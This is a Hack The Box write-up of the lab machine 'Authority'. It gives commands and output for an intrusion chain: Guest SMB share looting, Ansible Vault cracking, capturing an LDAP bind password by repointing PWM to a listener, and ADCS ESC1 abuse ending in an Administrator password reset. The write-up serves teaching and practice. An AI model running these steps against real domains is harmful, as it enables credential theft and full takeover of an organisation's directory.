# Authority — Hack The Box Writeup

| Property       | Value                                                                                                                    |
| -------------- | ------------------------------------------------------------------------------------------------------------------------ |
| **Machine**    | Authority                                                                                                                |
| **OS**         | Windows Server (Domain Controller, IIS 10.0)                                                                             |
| **IP**         | 10.129.229.56                                                                                                            |
| **Domain**     | authority.htb / authority.htb.corp                                                                                       |
| **Difficulty** | Medium                                                                                                                   |
| **Author**     | PeterTheFlower / Pitiliti1                                                                                               |
| **Tags**       | Active Directory, Guest SMB, RID Brute, Ansible Vault Cracking, PWM Password Manager, LDAP Capture, ADCS ESC1, Certipy, Pass-the-Hash |

---

## Summary

Authority is a Medium Windows box that is a Domain Conteoller (`authority.htb`). The surface is an IIS box on `80/tcp`, a password manager (PWM) on `8443/tcp`, and a full AD stack (Kerberos, LDAP, SMB, WinRM). The whole way in is a chain of small, under-rated misconfigurations.

Guest SMB is enabled and it can read the `Development` share, which turns out to hold the Ansible playbooks used to deploy the PWM service — including several **Ansible Vault** blobs and a `main.yaml` with the `ldap_admin_password` for PWM. The vaults are crackable (`ansible2john` + John), and the cracked vault password decrypts `svc_pwm`'s password, which logs us into the PWM configuration editor. From there we point PWM's LDAP URL at our own listener and capture the cleartext `svc_ldap` bind password as the service tries to reach it. With `svc_ldap` we have WinRM access (user flag, BloodHound-backed).

On the ADCS side, the `CorpVPN` template is **ESC1** (enrollee supplies the subject + client authentication), but only `Domain Computers` can enroll. Since `svc_ldap` can add computer accounts (default `ms-DS-MachineAccountQuota`), we create a machine account, request a certificate for `administrator@authority.htb` with the Administrator SID, authenticate to LDAP as Administrator, and reset the Administrator password. Then WinRM as Administrator for the root flag.

---

## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap -p- -Pn -v -sV -sC -T4 -oN nmap.txt 10.129.229.56
```

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP
3269/tcp  open  ssl/ldap
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
8443/tcp  open  ssl/http      Apache Tomcat (language: en)
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
...
Service Info: Host: AUTHORITY; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
|_clock-skew: mean: 2h59m39s, deviation: 0s, median: 2h59m39s
```

| Port       | State | Service          | Version / Notes                              |
|:-----------|:------|:-----------------|:---------------------------------------------|
| 53/tcp     | open  | DNS              | Simple DNS Plus                              |
| 80/tcp     | open  | HTTP             | Microsoft IIS httpd 10.0                     |
| 88/tcp     | open  | Kerberos         | Microsoft Windows Kerberos                   |
| 389/tcp    | open  | LDAP             | Domain `authority.htb`                       |
| 445/tcp    | open  | SMB              | signing required                             |
| 5985/tcp   | open  | WinRM            | Microsoft HTTPAPI httpd 2.0                  |
| 8443/tcp   | open  | HTTPS (Tomcat)   | PWM (password manager)                       |

> **Theory — what the port list tells us:**
> This is clearly a **Domain Controller** (`53` DNS, `88` Kerberos, `389/636` LDAP, `3268` Global Catalog, `9389` AD Web Services, `445` SMB). That immediately shapes the plan: AD is the battlefield. But rather than jumping straight at Kerberos, the interesting bit is the two app-layer services — `80/tcp` (IIS) and `8443/tcp` (a Tomcat-served thing that nmap labels generically). `5985` means WinRM is open, so if we ever get *any* valid domain credential with remote-access rights, we have a shell path. And `445` being open means SMB is the first thing to poke for anonymous/guest access.

### 1.2 Web — HTTP 80 and 8443

```bash
curl -I http://10.129.229.56:80
```

```
HTTP/1.1 200 OK
Content-Length: 703
Content-Type: text/html
Server: Microsoft-IIS/10.0
```

Just the default IIS page:

![IIS default landing page](images_writeup/iis_default_page.png)

Nothing there. Now `8443`:

```bash
curl -I https://10.129.229.56:8443 --insecure
```

```
HTTP/2 200
content-type: text/html;charset=ISO-8859-1
date: Tue, 08 Dec 2026 23:28:31 GMT
```

That's a **password manager** service — PWM v2.0.3 (`bc96802e`):

![PWM 2.0.3 login page](images_writeup/pwm_login_page.png)

> **Theory — why I noted the version:**
> A password manager on a DC is a juicy target: it's exactly the kind of service that has to store LDAP bind credentials somewhere to do its job.  There are not known vulnerabilities of PWM v2.0.3, but it  is self-hosted and configurable — if we can get into its config, we can abuse the fact that it *must* know how to talk to LDAP. I file the version away and move on; no obvious unauth bug is handed to us.

### 1.3 SMB, DNS, Guest Access

```bash
nxc smb 10.129.229.56
```

```
SMB   10.129.229.56   445   authority   [*] Windows 10 / Server 2019 Build 17763 x64 (name:authority) (domain:authority.htb) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
```

`Null Auth:True` — worth chasing. First a quick DNS check to see if a zone transfer is on the menu (it isn't):

```bash
dig axfr @10.129.229.56 authority.htb
```

```
; Transfer failed.
```

No AXFR. But an `ANY` query leaks the records — including a second A record `10.129.229.30` that's unreachable from my vantage point (`Destination Host Unreachable`), so I ignore it:

```bash
dig any @10.129.229.56 authority.htb
```

```
;; ANSWER SECTION:
authority.htb.   600   IN   A     10.129.229.30
authority.htb.   600   IN   A     10.129.229.56
authority.htb.   3600  IN   NS    authority.authority.htb.
authority.htb.   3600  IN   SOA   authority.authority.htb. hostmaster.htb.corp. 171 900 600 86400 3600
```

I add the host to `/etc/hosts` and try anonymous SMB. `rpcclient` with a null session can't touch SAMR:

```bash
rpcclient -U "%" 10.129.229.56
rpcclient $> enumdomusers
do_cmd: Could not initialise samr. Error was NT_STATUS_ACCESS_DENIED
```

`smbclient` null listing does work, though:

```bash
smbclient -N -L //10.129.229.56
```

```
        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        Department Shares Disk
        Development     Disk
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share
        SYSVOL          Disk      Logon server share
```

So **SMB null session is enabled**. `nxc` as null can't enumerate shares, but as **Guest** it can:

```bash
nxc smb 10.129.229.56 -u '' -p '' --shares
```

```
SMB         10.129.229.56   445    authority        [*] Windows 10 / Server 2019 Build 17763 x64 (name:authority) (domain:authority.htb) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.229.56   445    authority        [+] authority.htb\:
SMB         10.129.229.56   445    authority        [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

```bash
nxc smb 10.129.229.56 -u 'Guest' -p '' --shares
```

```
SMB   10.129.229.56   445   authority   [+] authority.htb\Guest:
SMB   10.129.229.56   445   authority   [*] Enumerated shares
SMB   10.129.229.56   445   authority   Share           Permissions   Remark
SMB   10.129.229.56   445   authority   -----           -----------   ------
SMB   10.129.229.56   445   authority   Department Shares
SMB   10.129.229.56   445   authority   Development     READ
SMB   10.129.229.56   445   authority   IPC$            READ          Remote IPC
```

```bash
nxc smb 10.129.229.56 -u 'Guest' -p '' --pass-pol
```

```
SMB         10.129.229.56   445    authority        [*] Windows 10 / Server 2019 Build 17763 x64 (name:authority) (domain:authority.htb) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.229.56   445    authority        [+] authority.htb\Guest:
```

```bash
nxc smb 10.129.229.56 -u 'Guest' -p '' --users
```

```
SMB         10.129.229.56   445    authority        [*] Windows 10 / Server 2019 Build 17763 x64 (name:authority) (domain:authority.htb) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.229.56   445    authority        [+] authority.htb\Guest:
```

> **Theory — the Guest foothold:**
> The Guest account is enabled, and although the password policy and user list come back empty (no useful enumeration through Guest), the important line is `Development  READ`. That's a real, readable share as an unauthenticated-ish user. The `Department Shares` share has no visible permission, so `Development` is where I look. 

Since `--users` is empty through Guest, I get usernames the harder way — RID brute:

```bash
nxc smb 10.129.229.56 -u 'Guest' -p '' --rid-brute
```

```
498: HTB\Enterprise Read-only Domain Controllers (SidTypeGroup)
500: HTB\Administrator (SidTypeUser)
501: HTB\Guest (SidTypeUser)
502: HTB\krbtgt (SidTypeUser)
...
517: HTB\Cert Publishers (SidTypeAlias)
...
1101: HTB\DnsAdmins (SidTypeAlias)
1601: HTB\svc_ldap (SidTypeUser)
```

`svc_ldap` jumps out, but no password yet. I scrape the user names into a wordlist for later:

```bash
cat rid_brute.txt | grep -i user | awk {'print $6'} | cut -d '\' -f 2 > usernames.txt
```

### 1.4 Pulling the Development Share

```bash
smbclient //10.129.229.56/Development -U 'Guest%'
```

```
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *
```

> **Theory — why mget the whole thing:**
> Devops shares are usually small and human-made. I'd rather grab everything recursively than guess filenames. What we get is the Ansible deployment tree for the PWM service — playbooks for `ADCS`, `LDAP`, `PWM`, `SHARE`, plus an inventory and a `main.yaml`.

The inventory leaks a ( invalid ) credential and the WinRM transport config:

```
ansible_user: administrator
ansible_password: Welcome1
ansible_port: 5985
ansible_connection: winrm
ansible_winrm_transport: ntlm
ansible_winrm_server_cert_validation: ignore
```

`administrator:Welcome1` is tempting but it's almost certainly a placeholder. The  `main.yaml` is  the PWM playbook  which renders into its config, and it carries **Ansible Vault** blobs:

```yaml
---
pwm_run_dir: "{{ lookup('env', 'PWD') }}"

pwm_hostname: authority.htb.corp

pwm_admin_login: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          326665343864...

pwm_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          3135633834...

ldap_uri: ldap://127.0.0.1/
ldap_base_dn: "DC=authority,DC=htb"
ldap_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          6330383130...
```

> **Theory — what these vaults are and why I want them:**
> Ansible Vaults are `AES256` blobs protected by a **single vault password** (PBKDF2-SHA256, 10k iterations, then AES). The plaintext login/password/ldap_admin_password are exactly the PWM admin creds and the LDAP bind password we'll need. The catch is that all three share the same vault password, so I only have to crack *one* to read them all. `ansible2john` turns a vault blob into a John/hashcat-compatible hash.

---

## 2. Initial Access — Vault Cracking into PWM, then LDAP Capture

### 2.1 Cracking the Ansible Vault

I convert the vault blobs to crackable hashes and run John with rockyou:

```bash
ansible2john admin_ansible_pass.hash > admin_ansible_pass_formated.hash
john --wordlist=/usr/share/wordlists/rockyou.txt --format=ansible admin_ansible_pass_formated.hash
```

```
Loaded 1 password hash (ansible, Ansible Vault [PBKDF2-SHA256 HMAC-256 256/256 AVX2 8x])
Cost 1 (iteration count) is 10000 for all loaded hashes
!@#$%^&*         (admin_ansible_pass_formated.hash)
1g 0:00:00:06 DONE
```

The vault password is `!@#$%^&*` — and it's universal across the file, so decrypting the login blob works with the same key (I also confirmed the login vault cracks to the same value):

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt --format=ansible admin_login_correct.hash
```

```
!@#$%^&*         (admin_login_correct.hash)
```

### 2.2 Reading the Vaults

With the vault password saved, `ansible-vault view` decrypts the interesting variables:

```bash
echo '!@#$%^&*' > vault_pass.txt
ansible-vault view login --vault-password-file vault_pass.txt
```

```
svc_pwm
```

```bash
ansible-vault view password --vault-password-file vault_pass.txt
```

```
pWm_@dm!N_!23
```

**Recovered credentials:** `svc_pwm : pWm_@dm!N_!23`

A quick check that they're valid domain creds:

```bash
nxc smb 10.129.229.56 -u 'svc_pwm' -p 'pWm_@dm!N_!23'
```

```
SMB   10.129.229.56   445   authority   [+] authority.htb\svc_pwm:pWm_@dm!N_!23 (Guest)
```

> **Theory — the underlying flaw:**
> The playbook that configures the PWM admin account stores its credentials as vaulted vars — but the *vault password itself* is weak (`!@#$%^&*`, a keyboard-walk) and the vault files are sitting on a share Guest can read. 

### 2.3 Abusing the PWM Configuration Editor

With `svc_pwm` I log into PWM's **configuration editor**:

![PWM configuration editor — logged in as svc_pwm](images_writeup/pwm_config_editor.png)

> **Theory — why hijack the LDAP URL:**
> PWM needs to bind to LDAP to function. Its configuration stores the LDAP URL it connects to (we saw `ldap_uri: ldap://127.0.0.1/` in the playbook). If I change that URL to point at **my** host and port, then trigger PWM's "Test LDAP Profile" , PWM will attempt an LDAP bind *to me*, sending the configured bind DN and — crucially — the bind password. A service that authenticates outward is a great way to steal its credential.

So I edit the LDAP URL to point at my attacker IP and a port I control:

![PWM config — LDAP URL pointed at the attacker host](images_writeup/pwm_ldap_url_capture.png)

And catch the bind on `389`:

```bash
nc -nlvp 389
```

```
Listening on 0.0.0.0 389
Connection received on 10.129.229.56 53391
0Y`T;CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb�lDaP_1n_th3_cle4r!
```

> **Theory — reading the capture:**
> The raw bind contains the bind DN `CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb` and, embedded right after it, the cleartext password `lDaP_1n_th3_cle4r!` — PWM was configured to bind over plain LDAP (`ldap://`), so there's no channel protection to hide it. This is the `ldap_admin_password` vault value in action.

**Recovered credentials:** `svc_ldap : lDaP_1n_th3_cle4r!`

Verify:

```bash
nxc smb 10.129.229.56 -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!'
```

```
SMB   10.129.229.56   445   authority   [+] authority.htb\svc_ldap:lDaP_1n_th3_cle4r!
```

### 2.4 BloodHound and User Flag

I collect the domain info as `svc_ldap`:

```bash
rusthound-ce -d authority.htb -u svc_ldap -p 'lDaP_1n_th3_cle4r!' -i 10.129.229.56 --ldaps -z
```

BloodHound shows `svc_ldap` has WinRM access — REMOTE MANAGEMENT USERS group.

![BloodHound — svc_ldap has WinRM rights](images_writeup/bloodhound_winrm_rights.png)

Bloodhound also shows that ADCS is supported in the domain.

![BloodHound — attack path view](images_writeup/bloodhound_attack_path.png)

That WinRM right plus an open `5985` means a direct shell:

```bash
evil-winrm -i authority.htb -u svc_ldap -p 'lDaP_1n_th3_cle4r!'
```

```powershell
*Evil-WinRM* PS C:\Users\svc_ldap\Desktop> type user.txt
87ccc8bf72b0512604ac993571aea231
```

**🚩 User flag obtained.**

---

## 3. Privilege Escalation — ADCS ESC1 to Domain Admin

### 3.1 Finding the Vulnerable Template

From the `svc_ldap` shell I enumerate ADCS with Certipy:

```bash
certipy-ad find -u 'svc_ldap@authority.htb' -p 'lDaP_1n_th3_cle4r!' -dc-ip 10.129.229.56 -target authority.authority.htb -vulnerable
```

The relevant template is `CorpVPN`:

```
Template Name                       : CorpVPN
Enabled                             : True
Client Authentication               : True
Enrollee Supplies Subject           : True
Certificate Name Flag               : EnrolleeSuppliesSubject
Extended Key Usage                  : ... Client Authentication ...
[+] User Enrollable Principals      : AUTHORITY.HTB\Domain Computers
[!] Vulnerabilities
  ESC1                              : Enrollee supplies subject and template allows client authentication.
```

> **Theory — ESC1 and the catch:**
> ESC1 is the classic "user supplies an arbitrary subject in a cert request" flaw. The template has `EnrolleeSuppliesSubject` **and** allows **Client Authentication**, so a requester can ask for a certificate with any UPN/SID they want — including `administrator@authority.htb`. That cert then authenticates as Administrator.
> The catch is who's allowed to enroll: **only `Domain Computers`**. `svc_ldap` is a user, so it can't request it directly. But `svc_ldap` can add machine accounts — the default `ms-DS-MachineAccountQuota` is **10** — so the move is: create a computer account, then request the cert as that machine.

### 3.2 Adding a Machine Account

```bash
impacket-addcomputer -computer-name 'PITILITIPC$' -computer-pass 'PCPass123!' -dc-ip 10.129.229.56 'authority.htb/svc_ldap:lDaP_1n_th3_cle4r!'
```

```
[*] Successfully added machine account PITILITIPC$ with password PCPass123!.
```

> **Theory — why this works:**
> `ms-DS-MachineAccountQuota` lets any authenticated user add up to 10 computer objects to the domain. Our new machine `PITILITIPC$` is now a `Domain Computer`, which puts it in the only principal that can enroll `CorpVPN`. This is the bridge from "user" to "computer" that ESC1 needs here.

### 3.3 Requesting an Administrator Certificate

I request the cert as the machine, spoofing the subject to Administrator's UPN and SID:

```bash
certipy-ad req -u 'PITILITIPC$@authority.htb' -p 'PCPass123!' -dc-ip 10.129.229.56 -target authority.authority.htb -ca AUTHORITY-CA -template CorpVPN -upn administrator@authority.htb -sid 'S-1-5-21-622327497-3269355298-2248959698-500'
```

> **Theory — the SID matters:**
> ESC1 lets us set the **UPN** to `administrator@authority.htb`, but modern PKINIT also puts the requester's SID in the certificate's security extension. If that SID is wrong (ours, not Administrator's), the DC may reject the logon or map to the wrong principal. So I pass `-sid` explicitly with Administrator's RID `500` — `...-500`. With the correct UPN *and* the correct SID, the resulting cert is a faithful Administrator identity. This produces `administrator.pfx`.

### 3.4 PKINIT Dead End, Then LDAP Shell

The natural next step is `certipy-ad auth` to get a TGT off the PFX. But this DC's KDC doesn't support the request:

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.229.56 -domain authority.htb -ldap-scheme ldaps
```

```
[*] Certificate identities:
[*]     SAN UPN: 'administrator@authority.htb'
[*]     SAN URL SID: 'S-1-5-21-622327497-3269355298-2248959698-500'
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP(KDC has no support for padata type)
```

> **Theory — `KDC_ERR_PADATA_TYPE_NOSUPP`:**
> This error means the KDC won't accept the PKINIT pre-authentication data pa-type we sent — typically because the DC has no KDC certificate usable for PKINIT, or the request format isn't supported. So the "cert → TGT" path is closed. But we don't strictly need a TGT: if the cert's issued-to identity has LDAP rights, we can authenticate over **LDAPS** directly with the PFX (`schannel`), which doesn't depend on PKINIT padata support.

Certipy's LDAP shell does exactly that — it binds to LDAPS with the certificate and gives us an authenticated-as-Administrator LDAP session:

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.229.56 -ldap-shell
```

```
[*] Connecting to 'ldaps://10.129.229.56:636'
[*] Authenticated to '10.129.229.56' as: 'u:HTB\\Administrator'
Type help for list of commands
```

We're now `HTB\Administrator` over LDAP. Among the shell's commands, `change_password` lets us reset the Administrator account:

```
# change_password administrator adminPass123!
Got User DN: CN=Administrator,CN=Users,DC=authority,DC=htb
Attempting to set new password of: adminPass123!
Password changed successfully!
```

> **Theory**
> With LDAP-authenticated-as-Administrator we have the rights to set the `unicodePwd` (via LDAPS, which is required). Resetting the password gives us a clean, known credential to log in with over WinRM — no DCSync needed, no PKINIT needed. The ESC1 cert was the *authentication*; LDAP gave us the *administrative action*.

### 3.5 Root Flag

```powershell
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..\Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
110b7c72e6cda8439774712ac64a95aa
```

**🚩 Root flag obtained: `110b7c72e6cda8439774712ac64a95aa`**

---

## 4. Attack Path Summary

```
          ┌──────────────────────────────┐
          │   Nmap — DC + IIS + PWM      │
          │   88/389/445/5985/8443       │
          └──────────────┬───────────────┘
                         │
          ┌──────────────▼───────────────┐
          │   Guest SMB enabled          │
          │   reads "Development" share  │
          │   ► Ansible playbooks        │
          │   ► vaulted creds in main.yaml │
          └──────────────┬───────────────┘
                         │  ansible2john + John
                         │  vault pass = !@#$%^&*
                         ▼
          ┌──────────────────────────────┐
          │   svc_pwm : pWm_@dm!N_!23    │
          │   ► PWM config editor        │
          │   repoint LDAP URI → attacker│
          └──────────────┬───────────────┘
                         │  nc -lvnp 389
                         │  cleartext bind captured
                         ▼
          ┌──────────────────────────────┐
          │   svc_ldap : lDaP_1n_th3_cle4r! │
          │   BloodHound → CanPSRemote   │
          │   ► evil-winrm ► 🚩 user.txt │
          └──────────────┬───────────────┘
                         │
          ┌──────────────▼───────────────┐
          │   Certipy find → CorpVPN ESC1│
          │   only Domain Computers enroll│
          └──────────────┬───────────────┘
                         │  addcomputer (MAQ=10)
                         │  req cert -upn administrator -sid ...-500
                         ▼
          ┌──────────────────────────────┐
          │   administrator.pfx          │
          │   PKINIT = KDC_ERR_PADATA    │
          │   ► certipy -ldap-shell      │
          │   connected as HTB\Admin     │
          │   ► change_password admin    │
          └──────────────┬───────────────┘
                         │  evil-winrm as Administrator
                         ▼
          ┌──────────────────────────────┐
          │   🚩 root.txt                │
          └──────────────────────────────┘
```

---

## 5. Tools Used

| Tool                | Purpose                                                              |
|:--------------------|:---------------------------------------------------------------------|
| **Nmap**            | Full TCP port scan, service/version detection                        |
| **NetExec (nxc)**   | SMB null/Guest enumeration, share listing, RID brute, cred checks    |
| **rpcclient**       | Attempted SAMR enumeration via null session                          |
| **smbclient**       | Anonymous listing and recursive `mget` of the `Development` share    |
| **dig**             | DNS AXFR / ANY record enumeration                                    |
| **ansible2john**    | Converting Ansible Vault blobs to crackable hashes                   |
| **John the Ripper** | Cracking the Ansible Vault password (`!@#$%^&*`)                     |
| **ansible-vault**   | Decrypting vaulted `svc_pwm` login/password                          |
| **Netcat**          | Catching the cleartext LDAP bind (`svc_ldap` password)               |
| **RustHound-CE**    | BloodHound collection as `svc_ldap`                                  |
| **Evil-WinRM**      | WinRM shells as `svc_ldap` then `Administrator`                      |
| **Certipy**         | ADCS enumeration, ESC1 cert request, LDAPS shell + password reset    |
| **Impacket**        | `addcomputer` to add a machine account for ESC1 enrollment           |

---

## 6. Lessons Learned

1. **A Guest-readable devops share is a credential store** — The whole foothold came from the `Development` share being readable by `Guest`. It held the deployment playbooks, and those playbooks carried vaulted secrets *and* the plaintext-y LDAP config. Always recursively pull devops/CI shares: they encode exactly how the environment authenticates.

2. **Ansible Vault is only as strong as its vault password** — All three vaults shared one password, and that password (`!@#$%^&*`) was a keyboard-walk that John broke in six seconds. One weak key unlocked the entire secrets file. When you find one vault blob, crack it — the win usually generalizes to everything else in the same file.

3. **Services that authenticate outward leak their credentials to whoever they authenticate against** — Repointing PWM's `ldap_uri` at my listener turned PWM into a credential courier: it bound to me over plain LDAP and handed over `svc_ldap`'s password in cleartext. Any configurable integration that does an outbound bind is a capture opportunity.

4. **ESC1's blocker is *enrollment permissions*, not the template** — The template was wide open (subject + client auth), but only `Domain Computers` could enroll. The default `ms-DS-MachineAccountQuota` of 10 let a plain user bridge that gap by adding a machine account. Always check the machine-account quota when a template is ESC1 but you're a user.

5. **`KDC_ERR_PADATA_TYPE_NOSUPP` doesn't end the cert route** — PKINIT failed, but LDAPS schannel authentication with the same PFX worked, and from there `change_password` got us Administrator. When one authentication path is blocked, ask what *else* the certificate can authenticate to — LDAP/LDAPS is often the quiet way in.

6. **The obvious, boring share is usually the intended path** — Before touching Kerberoasting or roasting tricks, the machine handed us everything through a read-only Guest share. The methodology that paid off was depth-first: enumerate what's readable, read it fully, follow the secrets — rather than reaching for the flashiest AD technique first.

---

## 7. References

- [HackTricks — Ansible Vault](https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html)
- [HackTricks — Certified Pre-Owned (ESC1)](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.html)
- [Certipy — AD CS abuse tool](https://github.com/ly4k/Certipy)
- [RustHound-CE — BloodHound collector](https://github.com/g0h4n/RustHound-CE)
- [Impacket — addcomputer](https://github.com/fortra/impacket)
- [MITRE ATT&CK — T1078.002 (Valid Accounts: Domain Accounts)](https://attack.mitre.org/techniques/T1078/002/)
- [MITRE ATT&CK — T1552.001 (Unsecured Credentials: Credentials in Files)](https://attack.mitre.org/techniques/T1552/001/)
- [MITRE ATT&CK — T1555 (Credentials from Password Stores)](https://attack.mitre.org/techniques/T1555/)
- [MITRE ATT&CK — T1649 (Steal or Forge Authentication Certificates)](https://attack.mitre.org/techniques/T1649/)
